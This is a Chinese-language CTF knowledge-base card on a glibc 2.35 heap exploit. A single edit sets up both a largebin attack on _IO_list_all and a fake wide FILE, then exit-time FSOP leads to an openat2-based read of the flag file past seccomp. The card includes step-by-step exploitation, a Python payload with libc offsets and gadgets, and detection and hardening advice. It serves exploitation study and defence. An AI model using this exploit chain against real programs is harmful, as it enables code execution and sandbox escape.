---
id: binary-pwn-heap-single-edit-largebin-fake-io-ck2-scheduling
title: 单次 edit 同时完成 largebin attack 与假 IO 布置：把假 FILE 放在 ck2 上，攻击后申请走 ck1 使 _IO_list_all 落到 ck2，exit 触发 wide FILE ORW
type: scenario
domain: binary
path: binary/pwn/heap
technique: single-edit-largebin-fake-io-ck2-scheduling
tags:
- pwn
- heap
- glibc235
- largebin
- io-list-all
- fsop
- wide-file
- openat2
- seccomp
- orw
- uaf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1124
  verified_at: '2026-12-13T06:27:47+08:00'
  notes: 已对照原文与图01-05核对：一次show/edit限制、_IO_wfile_jumps 在 libc+0x216F40(图01，+0x18槽为_IO_wfile_overflow，已修正原文的+0x28笔误)、ck2 上布置假IO并add出ck1使_IO_list_all落到ck2(正文)、假FILE偏移与exp一致、mprotect+openat2 ORW。dedup 候选中两张同尾部卡入口不同(溢出/open 与 UAF+setcontext)，单次edit调度技巧确为独立原子，--force 理由成立。无比赛名/题目名，未设版本(2.35为题目环境)。
url: /docs/binary/pwn/heap/binary-pwn-heap-single-edit-largebin-fake-io-ck2-scheduling/
draft: false
kb_aliases:
- 单次 edit largebin attack
- largebin 与假 IO 一次布置
- _IO_list_all 指向 ck2
- edit 次数受限 FSOP
- _IO_wfile_overflow 触发 ORW
- seccomp 禁用 open 改 openat2
---

## 一句话结论

菜单堆只给一次 show、一次 edit 机会时，可以在修 largebin chunk（ck2）的 `bk_nextsize` 做 largebin attack 的同一次 edit 中，把假 IO/FILE 直接布置在 ck2 上；攻击完成后 `_IO_list_all` 先指向 bin 中的 ck1，此时再把 ck1 通过一次 add 申请出来，利用出 bin 时的链表重写让 `_IO_list_all` 最终指向已写好假 FILE 的 ck2——一次 edit 同时完成“攻击写入”和“假 IO 布置”，随后 show 里的 exit 触发 `_IO_flush_all_lockp`，沿 `_IO_wfile_jumps`→`_IO_wfile_overflow`→wide vtable 调到 magic gadget 转 ORW；seccomp 禁用 open/openat 时用 openat2 替代。

## 原理

- **入口原语**：菜单 delete 存在 UAF（原文“delete 中 uaf”），但 show 与 edit 各只有一次机会。先通过 show 泄露 libc 与 heap 地址；libc 中 `libcbase+0x217000~0x217300` 区间被清零并不影响利用，因为 `_IO_wfile_jumps` 位于 `libcbase+0x216F40`（表基址，其 +0x18 槽即 `_IO_wfile_overflow`），仍然可用。
- **largebin attack 写 `_IO_list_all`**：glibc 2.35 的 largebin 插入在维护 `fd_nextsize/bk_nextsize` 链时执行“把 victim 写到 `victim->bk_nextsize->fd_nextsize`”，把待插入块（ck1）的 `bk_nextsize` 改成 `_IO_list_all - 0x20`，该写入就会把 victim 指针写进 `_IO_list_all` 变量（常规结果是 `_IO_list_all` 指向 ck1）。
- **单次 edit 的调度技巧**：常规需要在攻击后另找一次写机会把假 FILE 放到 `_IO_list_all` 指向的块上；edit 受限时，原文反过来——把假 IO 直接布置在被篡改的 largebin chunk（ck2）上，让 largebin attack 先使 `_IO_list_all` 指向 ck1，随后把 ck1 add 出来（从 bin 中取出）。取出 ck1 时 largebin 链表的重写会顺着链上的 ck2 把 `_IO_list_all` 的指向更新为 ck2（原文以调试器确认 `_IO_list_all` 最终指向 ck2），于是假 FILE 无需第二次写就位。
- **假 FILE 与触发**：假 FILE 布局为 `_flags=0`、函数指针槽放 `leave;ret` 等 pivot gadget、`bk_nextsize` 槽放 `_IO_list_all-0x20`，并在 0x48 处放 ROP 地址、0x90 处放 `_wide_data`（指向 fake+0xe0）、0xc8 处放主 vtable `_IO_wfile_jumps`（合法 vtable 区间），wide vtable（fake+0xe0+0xe8）的 +0x68 槽放 magic gadget（`libcbase+0x16A06A` 一类）。
- **为什么走 wide 路径**：exit 时 `_IO_flush_all_lockp` 遍历 `_IO_list_all`，按 `_mode` 与 `_wide_data->write_ptr > write_base` 判断 flush；宽数据写指针大于基址即进入 `_IO_wfile_overflow`，其内部 `_IO_WDOALLOCATE` 通过 `_wide_data->_wide_vtable->__doallocate` 间接调用，即 House of Apple 2 式的任意指针调用。
- **ORW 与 seccomp**：假 IO 的 pivot 把栈转到堆上 ROP：先 `mprotect(heap, 0x10000, 7)`，再执行 shellcode `openat2(-100, "flag", buf, 0x18)` + `read(3,...)` + `write(1,...)`。原文题目 ban 了 open/openat，因此用 openat2 系统调用替代；read/write 正常可用。
- **边界**：`_IO_list_all` 落到 ck2 依赖具体 bin 链表状态与 libc 版本（原文为题目环境）；不同版本需重算 `_IO_wfile_jumps`/gadget 偏移与 largebin 插入语义；假 FILE 的 vtable 必须在合法区间，`_wide_data` 链与 wide vtable 槽位需按 libc 结构精确布置；未复跑，置信度按中等处理。

## 触发条件

- glibc 2.35 一类带 tcache 与 largebin 检查的菜单堆，delete 后不清理指针（UAF）或存在等价的 stale 指针。
- 只有有限次 edit，但可以分配多个 0x400 以上的 large chunk 并控制至少一次 0x500 级写入。
- 能泄露 libc 与 heap 基址；`_IO_wfile_overflow` 未被题目清零逻辑波及。
- 程序以 exit/返回触发 `_IO_flush_all_lockp`，且 seccomp 限制可用 openat2 绕过。

## 利用步骤

1. 排布 large chunk 并用 show 泄露 libc、heap（原文 `libcbase = leak - 0x21b110`、`heapbase = leak - 0x1950`）。
2. delete 目标块制造 UAF，准备 ck1/ck2 两个 largebin 相关块；计算 `io_list_all = libcbase + _IO_list_all`、`fake_IO_addr = heapbase + 0x1950`。
3. 在一次 edit 中写入：ck2 的 `bk_nextsize = _IO_list_all - 0x20`，并在 ck2 上按假 FILE 布局填好 pivot、`_wide_data`、`_IO_wfile_jumps` 与 wide vtable 槽。
4. 通过 add 触发 largebin 插入攻击，使 `_IO_list_all` 指向 ck1。
5. 再 add 把 ck1 申请出来，使 bin 链表重写把 `_IO_list_all` 更新为 ck2（调试器确认）。
6. 选择 show（其内部调用 exit）触发 `_IO_flush_all_lockp`，假 FILE 走 `_IO_wfile_overflow`→wide vtable→magic gadget，pivot 到堆上 ROP；`mprotect` 后执行 openat2/read/write 的 shellcode 输出 flag。

## PoC

按原文 exp 整理的关键结构（偏移以目标 libc/堆布局为准，未复跑）：

```python
io_list_all  = libcbase + libc.sym['_IO_list_all']
fake_IO_addr = heapbase + 0x1950
magic_gadget = libcbase + 0x16A06A

payload  = p64(0) + p64(leave_ret) + p64(0) + p64(io_list_all - 0x20)
payload  = payload.ljust(0x38, b'\x00') + p64(rop_address)          # fake FILE+0x48
payload  = payload.ljust(0x90, b'\x00') + p64(fake_IO_addr + 0xe0)  # _wide_data
payload  = payload.ljust(0xc8, b'\x00') + p64(libcbase + 0x216F40)  # _IO_wfile_jumps
payload  = payload.ljust(0xd0 + 0xe0, b'\x00') + p64(fake_IO_addr + 0xe0 + 0xe8)
payload  = payload.ljust(0xd0 + 0xe8 + 0x68, b'\x00') + p64(magic_gadget)
payload += orw_rop            # flag\0 + mprotect + openat2/read/write shellcode
edit(1, payload)              # 一次 edit 同时改 bk_nextsize 与布置假 IO
add(0x550); add(0x510)        # 触发 largebin attack 并把 ck1 申请出去 -> _IO_list_all=ck2
show(1)                       # exit -> _IO_flush_all_lockp -> wide FILE ORW
```

## 变体与关联

- 同尾部不同入口的三张既有 verified 卡：[[binary-pwn-heap-glibc235-overflow-largebin-io-list-all-wide-file-orw]]（无 UAF 堆溢出入口 + 直接 open(2)）、[[binary-pwn-heap-largebin-io-list-all-wide-file-setcontext-orw]]（UAF stale slot + setcontext + openat2）、[[binary-pwn-heap-edit-oob-freed-largebin-house-of-apple2-orw]]（OOB 下标编辑 + House of Apple2）；本卡的差异原子是“单次 edit 同时完成 largebin 攻击字段与假 IO 布置，并通过申请出 ck1 把 `_IO_list_all` 调度到 ck2”。
- 其它 FSOP 变体：[[binary-pwn-heap-house-of-apple-2-stderr-fsop]]、[[binary-pwn-heap-house-of-cat-wfile-seekoff-wide-vtable-bypass-vtable-check]]。
- seccomp 禁 open 时用 `openat2` 替代的通用思路见 [[binary-pwn-sandbox-escape-seccomp-openat2-pipe-splice]]（不同场景）。
- 边界：libc 版本/偏移必须匹配；假 FILE 的 wide vtable 必须落在合法 vtable 区间且 `_mode`/write_ptr 条件满足；bin 链表状态不同会让 ck2 调度失效。

## 检测与防御

- **检测**：`_IO_list_all` 指向堆地址、largebin chunk 的 `bk_nextsize` 被改写为 libc `_IO_list_all` 附近、exit 时触发 `_IO_wfile_overflow`/`_IO_WDOALLOCATE` 间接调用；崩溃现场出现 `_IO_flush_all_lockp` 回溯与堆上伪 FILE。
- **修复**：delete 后清空指针并限制 edit 长度；对 largebin 链表字段做完整性校验；seccomp 白名单需同时覆盖 openat2 的 syscall 号，避免“禁了 openat 却放行 openat2”。
- **加固**：升级 glibc 不消除所有 FSOP；启用分配器 instrumentation 监控 `_IO_list_all` 与 largebin `bk_nextsize` 异常写入。
